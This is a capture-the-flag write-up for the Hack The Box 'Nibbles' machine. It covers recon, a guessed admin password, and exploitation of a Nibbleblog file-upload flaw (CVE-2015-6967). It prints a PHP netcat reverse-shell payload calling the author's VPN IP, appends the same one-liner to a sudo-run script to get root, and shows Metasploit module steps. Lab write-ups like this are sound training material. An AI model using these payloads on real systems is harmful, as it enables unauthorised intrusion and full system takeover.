---
type: writeup
date: 2026-12-24
source: htb
category: privilege escalation
difficulty: easy
status: complete
tags:
  - web
---

## Target

- An easy box: an authenticated file upload in Nibbleblog (CVE-2015-6967) gets a user shell, and a writable root-owned `sudo` script gets root.
- 10.129.200.170

## Recon

Performed an initial nmap scan to get a list of the open ports.
```bash
┌─[sleepylegs@parrot]─[~/htb/nibbles]
└──╼ $nmap -sC -sV -oA nibbles_initial 10.129.200.170
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-23 23:32 EST
Stats: 0:00:09 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
Service scan Timing: About 50.00% done; ETC: 23:32 (0:00:06 remaining)
Nmap scan report for 10.129.15.67
Host is up (0.090s latency).
Not shown: 998 closed tcp ports (conn-refused)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 c4:f8:ad:e8:f8:04:77:de:cf:15:0d:63:0a:18:7e:49 (RSA)
|   256 22:8f:b1:97:bf:0f:17:08:fc:7e:2c:8f:e9:77:3a:48 (ECDSA)
|_  256 e6:ac:27:a3:b5:a9:f1:12:3c:34:a5:5d:5b:eb:3d:e9 (ED25519)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache/2.4.18 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 12.76 seconds
```

The initial scan showed the open ports - 22 [SSH](glossary:ssh) and 80 HTTP.

Navigating to the website to explore port 80 reveals only a hello world page, but the source code provides a hint to explore.

![](images/nibbles/nibbles-port80-recon-1.png)
![](images/nibbles/nibbles-nibbleblog.png)

The nibbleblog site itself reveals nothing interesting so I ran [gobuster](glossary:gobuster) to find hidden directories and files for further recon.

```bash
┌─[✗]─[sleepylegs@parrot]─[~/htb/nibbles]
└──╼ $gobuster dir -u http://10.129.200.170/nibbleblog -w /usr/share/seclists/Discovery/Web-Content/common.txt
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.129.15.67/nibbleblog
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.htaccess            (Status: 403) [Size: 307]
.hta                 (Status: 403) [Size: 302]
.htpasswd            (Status: 403) [Size: 307]
README               (Status: 200) [Size: 4628]
admin                (Status: 301) [Size: 323] [--> http://10.129.15.67/nibbleblog/admin/]
admin.php            (Status: 200) [Size: 1401]
content              (Status: 301) [Size: 325] [--> http://10.129.15.67/nibbleblog/content/]
index.php            (Status: 200) [Size: 2987]
languages            (Status: 301) [Size: 327] [--> http://10.129.15.67/nibbleblog/languages/]
plugins              (Status: 301) [Size: 325] [--> http://10.129.15.67/nibbleblog/plugins/]
themes               (Status: 301) [Size: 324] [--> http://10.129.15.67/nibbleblog/themes/]
Progress: 4751 / 4751 (100.00%)
===============================================================
Finished
===============================================================
```

There is an admin page and a content directory that seem interesting.
After navigating over to `/content/private/users.xml` I found 'admin' to be a valid username for login, and an IP that tried logging in using it. 

```xml
<users>
	<user username="admin">
		<id type="integer">0</id>
		<session_fail_count type="integer">0</session_fail_count>
		<session_date type="integer">1514544131</session_date>
	</user>
	<blacklist type="string" ip="10.10.10.1">
		<date type="integer">1512964659</date>
		<fail_count type="integer">1</fail_count>
	</blacklist>
</users>
```

`/content/private/config.xml` doesn't mention much other than the word 'nibbles' which is a lucky guess for the admin password, and we're in through `/admin.php`.

![](images/nibbles/nibbles-adminpanel.png)

`gobuster` also revealed a README page, which states that the nibbleblog version in use is 4.0.3. 

```text
====== Nibbleblog ======
Version: v4.0.3
Codename: Coffee
Release date: 2014-04-01
...
```

There is a file upload vulnerability ([here](https://www.rapid7.com/db/modules/exploit/multi/http/nibbleblog_file_upload/)) on nibbleblog My Image plugin on all versions before 4.0.5. There is a metasploit module for this, but doing it manually is pretty straightforward as well.

Going into Plugins -> My Image -> Configure gives this panel.

![](images/nibbles/nibbles-myimage.png)

Here I can upload a custom my_image.php with the following Bash one-liner as the PHP script to get access to a reverse shell:

```bash
<?php system ("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.16.206 9443 >/tmp/f"); ?>
```

Here 10.10.16.206 is my `tun0` VPN ip, and I am using port 9443 to catch the [reverse shell](glossary:reverse-shell) on my [netcat](glossary:netcat) listener. I upload the image, save changes, and get a bunch of errors on the UI, but I can get a reverse shell going now.

Performing a curl command on my own terminal or navigating to `/nibbleblog/content/private/plugins/my_image/image.php` starts the reverse shell.

```bash
┌─[✗]─[sleepylegs@parrot]─[~/htb/nibbles]
└──╼ $nc -lvnp 9443
Listening on 0.0.0.0 9443
Connection received on 10.129.200.170 46912
/bin/sh: 0: can't access tty; job control turned off
$ id
uid=1001(nibbler) gid=1001(nibbler) groups=1001(nibbler)
```

## Privilege Escalation

Browsing the `/home/nibbler/` reveals `personal.zip`, which contains a world-writable script monitor.sh. Running `sudo -l` also gave the same information.

```bash
 head monitor.sh
                  ####################################################################################################
                  #                                        Tecmint_monitor.sh                                        #
                  # Written for Tecmint.com for the post www.tecmint.com/linux-server-health-monitoring-script/      #
                  # If any bug, report us in the link below                                                          #
                  # Free to use/edit/distribute the code below by                                                    #
                  # giving proper credit to Tecmint.com and Author                                                   #
                  #                                                                                                  #
                  ####################################################################################################
#! /bin/bash
# unset any variable which system may be using
$ sudo -l
Matching Defaults entries for nibbler on Nibbles:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User nibbler may run the following commands on Nibbles:
    (root) NOPASSWD: /home/nibbler/personal/stuff/monitor.sh
```

The nibbler user can run the script as root, so appending a shell at the end of this script and execute it with `sudo`, we should get a reverse shell back as the root user. This time setting the listening port as 8443. 

```bash
echo 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.16.206 8443 >/tmp/f' | tee -a monitor.sh
```

Then on another terminal start the listener by running nc on port 8443 to get the root reverse shell, where we find the flag.

```bash
┌─[✗]─[sleepylegs@parrot]─[~]
└──╼ $nc -lvnp 8443
Listening on 0.0.0.0 8443
Connection received on 10.129.200.170 35080
/bin/sh: 0: can't access tty; job control turned off
# id
uid=0(root) gid=0(root) groups=0(root)
# cd /root
# ls
root.txt
# cat root.txt
…
```

## Metasploit

The above can be done rather easily using the metasploit module `exploit/multi/http/nibbleblog_file_upload`. 

This exploit requires an authenticated user, and we already guessed the admin credentials.

```bash
msfconsole
search nibbleblog
use 0
show options
```

I set up the options as follows, using my `tun0` HTB VPN as the `lhost`:

```bash
set password nibbles
set rhosts 10.129.200.170
set targeturi nibbleblog
set lhost 10.10.16.206
set username admin
```

Running the exploit:

```bash
[msf](Jobs:0 Agents:0) exploit(multi/http/nibbleblog_file_upload) >> exploit
[*] Started reverse TCP handler on 10.10.16.206:4444
[*] 10.129.200.170 - Command shell session 2 closed.
[*] 10.129.200.170 - Command shell session 3 closed.
[*] 10.129.200.170 - Command shell session 5 closed.
[*] 10.129.200.170 - Command shell session 6 closed.
[+] Deleted image.php
[*] Command shell session 1 opened (10.10.16.206:4444 -> 10.129.200.170:53498) at 2026-12-25 00:59:51 -0500
[-] Command shell session 4 is not valid and will be closed
[*] 10.129.200.170 - Command shell session 4 closed.
[*] 10.129.200.170 - Command shell session 8 closed.
[-] Command shell session 7 is not valid and will be closed
[*] 10.129.200.170 - Command shell session 7 closed.
[-] Command shell session 9 is not valid and will be closed
[*] 10.129.200.170 - Command shell session 9 closed.
[*] 10.129.200.170 - Command shell session 11 closed.
[-] Command shell session 10 is not valid and will be closed
[*] 10.129.200.170 - Command shell session 10 closed.

[*] 10.129.200.170 - Command shell session 12 closed.
id
uid=1001(nibbler) gid=1001(nibbler) groups=1001(nibbler)
```

From here, the same steps can be followed to get access to root.txt.

## Lessons Learned

**Delays**

- I initially thought those command shell sessions closing were errors, but the shell did open. There was just no prompt. I just typed id and got to know that I have access to the shell as the `nibbler` user. 

**New tricks**

- A reverse shell basically executes commands on the target server using the identity and permissions of the compromised local user `nibbler`. By uploading a payload through the *My Image* plugin, I gained a shell running as `nibbler`. Running `sudo -l` allowed me to see what all scripts `nibbler` can run as root without a password. By appending a bash reverse shell payload and running it with `sudo` I escalated my access to `root`.
- Moving from a local user `nibbler` to the `root` user using one liner reverse shell payloads. 
- Running a bash script that contains a reverse shell as `sudo` gives a `root` reverse shell.
